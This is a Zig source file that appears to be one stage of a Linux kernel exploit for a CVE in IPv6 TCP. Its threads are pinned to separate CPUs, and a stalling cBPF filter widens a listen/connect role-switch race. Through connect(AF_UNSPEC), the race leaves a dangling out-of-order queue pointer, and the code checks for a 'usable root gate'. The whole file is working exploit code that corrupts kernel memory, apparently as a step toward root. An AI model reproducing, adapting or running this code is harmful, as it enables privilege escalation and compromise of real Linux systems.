//! CVE-2026-143204 trigger: the IPv6 TCP listen/connect role-switch race
//!
//! Four threads are pinned to four different CPUs:
//!   old   : connected "old" child that gets purged
//!   morph : parent of the listener, performs connect(AF_UNSPEC)
//!   V     : connects the victim socket to Q's address (no data)
//!   Q     : connects Q to the victim's address, sends 96 'L' + 64 'V'
//!
//! The victim socket carries a 4082-instruction cBPF filter that stalls the
//! Q->V SYN+data packet inside tcp_filter(); while it is stalled, morph
//! flips sk_state away from TCP_LISTEN so tcp_v6_rcv() still routes the
//! packet into tcp_check_req(), creating a child whose ooo queue is then
//! purged while the parent's `ooo_last_skb` is left dangling.

const std = @import("std");
const s = @import("xr_sys.zig");
const sys = @import("sys.zig");
const net = @import("xr_net.zig");
const log = @import("log.zig");

const PORT_GAP = 4096;
const BASE_PORT = 20000;
const LOST_LEN = 96;
const OOO_LEN = 64;
const JOIN_TIMEOUT_MS = 2000;
const ATTEMPT_NO: u32 = 1;

pub const Config = struct {
    delay_us: u32 = 70,
    lead_ns: u64 = 10_000,
    port_offset: u32 = 0,
};

const TCP_INFO_UNACKED: usize = 24;
const TCP_INFO_OOOPACK: usize = 224;
const TCP_INFO_LEN: usize = 248;

/// Set once any attempt has executed connect(AF_UNSPEC); from then on the
/// process owns sockets that may still reference freed skbs.  Any fatal
/// error must quarantine instead of exiting (closing the fds would free the
/// dangling objects a second time).
pub var hazard_retained: bool = false;

fn readTcpInfoU32(fd: i32, off: usize) s.SysError!u32 {
    var buf: [TCP_INFO_LEN]u8 align(8) = @splat(0);
    var len: u32 = TCP_INFO_LEN;
    try s.getsockopt(fd, s.IPPROTO_TCP, s.TCP_INFO, &buf, &len);
    return std.mem.readInt(u32, buf[off..][0..4], .native);
}

pub fn readOoopack(fd: i32) s.SysError!u32 {
    return readTcpInfoU32(fd, TCP_INFO_OOOPACK);
}

pub fn readUnacked(fd: i32) s.SysError!u32 {
    return readTcpInfoU32(fd, TCP_INFO_UNACKED);
}

const MemInfo = struct { rmem: u32, backlog: u32 };

fn readMeminfo(fd: i32) s.SysError!MemInfo {
    var info: [10]u32 align(4) = @splat(0);
    var len: u32 = @sizeOf(@TypeOf(info));
    try s.getsockopt(fd, s.SOL_SOCKET, s.SO_MEMINFO, &info, &len);
    if (len < 8 * 4) return error.ProtocolError;
    return .{ .rmem = info[0], .backlog = info[7] };
}

fn errName(e: ?s.SysError) []const u8 {
    return if (e) |x| @errorName(x) else "ok";
}

fn nowNs() u64 {
    return s.fastNowNs();
}

fn busyWaitUs(us: u32) void {
    const end = nowNs() + @as(u64, us) * 1000;
    while (nowNs() < end) {
        std.atomic.spinLoopHint();
    }
}

fn waitNonZero(word: *u32, timeout_ms: i64) bool {
    // Tight spin like the reference (distinct_wait_nonzero): sched_yield()
    // in the barrier window shifts the lane timing by microseconds.
    const dl_ns = nowNs() + @as(u64, @intCast(timeout_ms)) * 1_000_000;
    while (s.load32(word) == 0) {
        if (nowNs() >= dl_ns or s.expired()) return false;
        std.atomic.spinLoopHint();
    }
    return true;
}

const OldArg = struct {
    ready: u32 = 0,
    go: u32 = 0,
    cancel: u32 = 0,
    armed: u32 = 0,
    done: u32 = 0,
    err: ?s.SysError = null,
    armed_ns: u64 = 0,
    done_ns: u64 = 0,
    port: u16 = 0,
    cpu: u32 = 0,
    fd: i32 = -1,
};

const Lane = struct {
    ready: u32 = 0,
    go: u32 = 0,
    cancel: u32 = 0,
    done: u32 = 0,
    dest: s.SockaddrIn6 = undefined,
    old: *OldArg = undefined,
    start_ns: u64 = 0,
    deadline_ms: i64 = 0,
    fd: i32 = -1,
    cpu: u32 = 0,
    sender: bool = false,
    l_done: bool = false,
    v_done: bool = false,
    l_before_v: bool = false,
    peer_inflight_at_v: bool = false,
    peer_inflight_sampled: bool = false,
    final_error: ?s.SysError = null,
};

fn gotoFail(a: *OldArg) void {
    if (a.err == null) a.err = error.InputOutput;
    s.store32(&a.ready, 1);
    s.store32(&a.armed, 1);
    s.store32(&a.done, 1);
}

fn oldThread(arg: usize) callconv(.c) u8 {
    const a: *OldArg = @ptrFromInt(arg);
    _ = s.setAffinity(a.cpu) catch {};
    const addr = s.SockaddrIn6{
        .family = s.AF_INET6,
        .port = net.htons(a.port),
        .addr = net.loopbackAddr6(),
    };
    a.fd = s.socket(s.AF_INET6, s.SOCK_STREAM | s.SOCK_NONBLOCK | s.SOCK_CLOEXEC, 0) catch |err| {
        a.err = err;
        gotoFail(a);
        return 0;
    };
    net.setIntOpt(a.fd, s.IPPROTO_TCP, s.TCP_NODELAY, 1) catch |err| {
        a.err = err;
        gotoFail(a);
        return 0;
    };
    net.connectUntil(a.fd, &addr, @sizeOf(s.SockaddrIn6), sys.nowMs() + 500) catch |err| {
        a.err = err;
        gotoFail(a);
        return 0;
    };
    s.store32(&a.ready, 1);
    while (s.load32(&a.go) == 0) {
        if (s.load32(&a.cancel) != 0) {
            a.err = error.Canceled;
            gotoFail(a);
            return 0;
        }
        std.atomic.spinLoopHint();
    }
    if (s.load32(&a.cancel) != 0) {
        a.err = error.Canceled;
        gotoFail(a);
        return 0;
    }
    s.store32(&a.armed, 1);
    a.armed_ns = nowNs();
    net.sendOnce(a.fd, "P") catch |err| {
        a.err = err;
    };
    a.done_ns = nowNs();
    s.store32(&a.done, 1);
    return 0;
}

fn sampleV(l: *Lane, sent_ok: bool) void {
    if (!sent_ok) return;
    l.v_done = true;
    l.l_before_v = l.l_done;
    l.peer_inflight_at_v = s.load32(&l.old.done) == 0;
    l.peer_inflight_sampled = true;
}

fn trySend(fd: i32, buf: []const u8) bool {
    const n = s.sendto(fd, buf, s.MSG_DONTWAIT | s.MSG_NOSIGNAL) catch return false;
    return n == buf.len;
}

fn dualThread(arg: usize) callconv(.c) u8 {
    const l: *Lane = @ptrFromInt(arg);
    _ = s.setAffinity(l.cpu) catch {};
    var lost: [LOST_LEN]u8 = @splat('L');
    var vdata: [OOO_LEN]u8 = @splat('V');
    s.store32(&l.ready, 1);
    while (s.load32(&l.go) == 0) {
        if (s.load32(&l.cancel) != 0) {
            l.final_error = error.Canceled;
            s.store32(&l.done, 1);
            return 0;
        }
        std.atomic.spinLoopHint();
    }
    if (s.load32(&l.cancel) != 0) {
        l.final_error = error.Canceled;
        s.store32(&l.done, 1);
        return 0;
    }
    while (nowNs() < l.start_ns) std.atomic.spinLoopHint();
    s.connect(l.fd, &l.dest, @sizeOf(s.SockaddrIn6)) catch |err| switch (err) {
        error.InProgress, error.AlreadyInProgress, error.Interrupted, error.AlreadyConnected => {},
        else => {
            l.final_error = err;
            s.store32(&l.done, 1);
            return 0;
        },
    };
    if (l.sender) {
        l.l_done = trySend(l.fd, &lost);
        sampleV(l, trySend(l.fd, &vdata));
    }
    net.connectUntil(l.fd, &l.dest, @sizeOf(s.SockaddrIn6), l.deadline_ms) catch |err| {
        l.final_error = err;
        s.store32(&l.done, 1);
        return 0;
    };
    if (l.sender and !l.l_done) {
        l.l_done = trySend(l.fd, &lost);
    }
    if (l.sender and l.l_done and !l.v_done) {
        sampleV(l, trySend(l.fd, &vdata));
    }
    if (l.sender and (!l.l_done or !l.v_done)) l.final_error = error.InputOutput;
    s.store32(&l.done, 1);
    return 0;
}

pub const Fds = struct { victim: i32, q: i32 };

pub const Result = struct {
    fds: ?Fds = null,
    attempt: u32 = 0,
    victim_ooo: u32 = 0,
    hazardous: bool = false,
};

pub const Run = struct {
    outcome: s.Outcome,
    result: Result = .{},
};

fn unblockAll(old: *OldArg, v: *Lane, q: *Lane) void {
    s.store32(&old.cancel, 1);
    s.store32(&old.go, 1);
    s.store32(&v.cancel, 1);
    s.store32(&v.go, 1);
    s.store32(&q.cancel, 1);
    s.store32(&q.go, 1);
}

const Attempt = struct {
    vth: ?s.Thread = null,
    qth: ?s.Thread = null,
    oth: ?s.Thread = null,

    fn joinOpt(t: *?s.Thread) void {
        if (t.*) |th| {
            s.join(th, JOIN_TIMEOUT_MS) catch {};
            t.* = null;
        }
    }

    fn finish(self: *Attempt, old: *OldArg, v: *Lane, q: *Lane) void {
        // Any thread still waiting on its go flag has to be told to stop
        // before we wait for it, otherwise join would block.
        s.store32(&v.go, 1);
        s.store32(&q.go, 1);
        s.store32(&old.go, 1);
        joinOpt(&self.vth);
        joinOpt(&self.qth);
        joinOpt(&self.oth);
    }
};

fn abortAttempt(th: *Attempt, old: *OldArg, v: *Lane, q: *Lane, vfd: i32, qfd: i32) void {
    unblockAll(old, v, q);
    th.finish(old, v, q);
    sys.close(vfd);
    sys.close(qfd);
}

fn makeHazardResult(outcome: s.Outcome, fds: ?Fds, victim_ooo: u32) Run {
    return .{
        .outcome = outcome,
        .result = .{
            .fds = fds,
            .attempt = ATTEMPT_NO,
            .victim_ooo = victim_ooo,
            .hazardous = true,
        },
    };
}

/// One gate attempt (the caller runs a fresh attempt per stage).
/// `.ok` = usable root gate; `.miss` = retryable gate miss (fds after morph
/// stay open); `.fatal` = post-gate failure, quarantine.
pub fn runDualRace(cfg: *const Config, filter: []const net.SockFilter, old_cpu: u32, morph_cpu: u32, v_cpu: u32, q_cpu: u32) Run {
    _ = s.setAffinity(morph_cpu) catch {};
    const vport: u16 = @intCast(BASE_PORT + cfg.port_offset);
    const qport: u16 = @intCast(BASE_PORT + PORT_GAP + cfg.port_offset);
    const victim = net.makeVictim(vport, filter) catch |err| {
        log.eprint("[race] makeVictim port={d} err={s}\n", .{ vport, @errorName(err) });
        return .{ .outcome = .miss };
    };
    const vfd = victim.fd;
    const q_ep = net.makeQ(qport) catch |err| {
        log.eprint("[race] makeQ port={d} err={s}\n", .{ qport, @errorName(err) });
        sys.close(vfd);
        return .{ .outcome = .miss };
    };
    const qfd = q_ep.fd;

    var old = OldArg{ .port = @byteSwap(victim.addr.port), .cpu = old_cpu };
    var v = Lane{ .dest = q_ep.addr, .old = &old, .fd = vfd, .cpu = v_cpu, .sender = false };
    var q = Lane{ .dest = victim.addr, .old = &old, .fd = qfd, .cpu = q_cpu, .sender = true };
    var th = Attempt{};

    th.vth = s.spawn(dualThread, @intFromPtr(&v)) catch |err| {
        log.eprint("[race] spawn v failed err={s}\n", .{@errorName(err)});
        sys.close(vfd);
        sys.close(qfd);
        return .{ .outcome = .miss };
    };
    th.qth = s.spawn(dualThread, @intFromPtr(&q)) catch |err| {
        log.eprint("[race] spawn q failed err={s}\n", .{@errorName(err)});
        abortAttempt(&th, &old, &v, &q, vfd, qfd);
        return .{ .outcome = .miss };
    };
    if (!waitNonZero(&v.ready, 2000) or !waitNonZero(&q.ready, 2000)) {
        log.eprint("[race] lane ready timeout v={} q={}\n", .{ s.load32(&v.ready) != 0, s.load32(&q.ready) != 0 });
        abortAttempt(&th, &old, &v, &q, vfd, qfd);
        return .{ .outcome = .miss };
    }
    th.oth = s.spawn(oldThread, @intFromPtr(&old)) catch |err| {
        log.eprint("[race] spawn old failed err={s}\n", .{@errorName(err)});
        abortAttempt(&th, &old, &v, &q, vfd, qfd);
        return .{ .outcome = .miss };
    };
    if (!waitNonZero(&old.ready, 2000) or old.err != null) {
        log.eprint("[race] old failed ready={} err={s}\n", .{ s.load32(&old.ready) != 0, errName(old.err) });
        abortAttempt(&th, &old, &v, &q, vfd, qfd);
        return .{ .outcome = .miss };
    }
    s.store32(&old.go, 1);
    if (!waitNonZero(&old.armed, 2000)) {
        log.eprint("[race] old armed timeout\n", .{});
        abortAttempt(&th, &old, &v, &q, vfd, qfd);
        return .{ .outcome = .miss };
    }
    busyWaitUs(cfg.delay_us);

    var unspec = s.Sockaddr{ .family = s.AF_UNSPEC, .data = @splat(0) };
    s.connect(vfd, &unspec, @sizeOf(s.Sockaddr)) catch |err| {
        // role switch failed; no dangling state to preserve
        log.eprint("[race] morph connect failed err={s}\n", .{@errorName(err)});
        abortAttempt(&th, &old, &v, &q, vfd, qfd);
        return .{ .outcome = .miss };
    };
    // The listener is now morphed.  From here on the victim's ooo_last_skb
    // may be dangling: never close the fds or exit on failure.
    hazard_retained = true;

    const start = nowNs() + cfg.lead_ns;
    const dl = sys.nowMs() + 500;
    v.start_ns = start;
    q.start_ns = start;
    v.deadline_ms = dl;
    q.deadline_ms = dl;
    s.store32(&v.go, 1);
    s.store32(&q.go, 1);
    if (!waitNonZero(&v.done, 500) or !waitNonZero(&q.done, 500)) {
        s.store32(&v.cancel, 1);
        s.store32(&q.cancel, 1);
    }
    // Join the two lanes before inspecting their results: they can no
    // longer touch the socket fds afterwards.
    Attempt.joinOpt(&th.vth);
    Attempt.joinOpt(&th.qth);

    const ooo0_opt: ?u32 = readOoopack(vfd) catch null;
    const ooo0: u32 = ooo0_opt orelse 0;
    const candidate = q.v_done and q.peer_inflight_sampled and q.peer_inflight_at_v and ooo0 > 0;
    const connected = v.final_error == null and q.final_error == null;
    var usable = candidate and connected and q.l_before_v;

    var ooo_after: u32 = 0;
    var rmem: u32 = 0xffffffff;
    var backlog: u32 = 0xffffffff;
    var mem_err: ?s.SysError = null;

    if (usable) {
        net.setIntOpt(vfd, s.IPPROTO_IPV6, s.IPV6_MINHOPCOUNT, 200) catch {
            s.store32(&old.cancel, 1);
            Attempt.joinOpt(&th.oth);
            return makeHazardResult(.fatal, .{ .victim = vfd, .q = qfd }, ooo0);
        };
        const old_done = waitNonZero(&old.done, 2000) and old.err == null;
        Attempt.joinOpt(&th.oth);
        if (!old_done) {
            return makeHazardResult(.fatal, .{ .victim = vfd, .q = qfd }, ooo0);
        }
        if (readOoopack(vfd)) |oa| {
            ooo_after = oa;
        } else |_| {}
        if (readMeminfo(vfd)) |mi| {
            rmem = mi.rmem;
            backlog = mi.backlog;
        } else |err| {
            mem_err = err;
        }
        const root_ok = ooo0_opt != null and ooo_after != 0 and mem_err == null and rmem == 0 and backlog == 0;
        usable = root_ok;
        if (!root_ok) {
            // The old child's 'P' triggers the purge asynchronously; right
            // after join the rmem accounting can still show the queued skb
            // for a few scheduler ticks.  Give the purge a short window to
            // settle before declaring the gate missed.
            var wait_i: u32 = 0;
            while (wait_i < 100) : (wait_i += 1) {
                sys.usleep(1000);
                const oa2: ?u32 = readOoopack(vfd) catch null;
                if (oa2) |x| ooo_after = x;
                if (readMeminfo(vfd)) |mi| {
                    rmem = mi.rmem;
                    backlog = mi.backlog;
                    mem_err = null;
                } else |err| {
                    mem_err = err;
                }
                if (oa2 != null and oa2.? > 0 and mem_err == null and rmem == 0 and backlog == 0) {
                    log.print("[race] gate settled after {d}ms rmem={d} backlog={d} ooo={d}\n", .{ wait_i + 1, rmem, backlog, ooo_after });
                    usable = true;
                    break;
                }
            }
        }
        if (usable) {
            log.print("[race] gate ok ooo={d} rmem={d} backlog={d}\n", .{ ooo_after, rmem, backlog });
        }
    }

    // The old thread has finished (or been told to stop otherwise).
    Attempt.joinOpt(&th.oth);

    if (usable) {
        return makeHazardResult(.ok, .{ .victim = vfd, .q = qfd }, ooo0);
    }
    log.eprint("[race] gate miss a={d} cand={} conn={} l_before_v={} v_done={} inflight={} inflight_sampled={} ooo0={d} v_err={s} q_err={s} ooaa={d} rmem={d} backlog={d} rmem_err={s} old_done={}\n", .{
        ATTEMPT_NO,                          candidate,              connected,              q.l_before_v, q.v_done, q.peer_inflight_at_v, q.peer_inflight_sampled,
        ooo0,                                errName(v.final_error), errName(q.final_error), ooo_after,    rmem,     backlog,              errName(mem_err),
        @as(bool, s.load32(&old.done) != 0),
    });
    // The role switch left dangling state: keep all fds open and return a
    // miss so the caller can decide whether to try another stage.
    return makeHazardResult(.miss, null, ooo0);
}
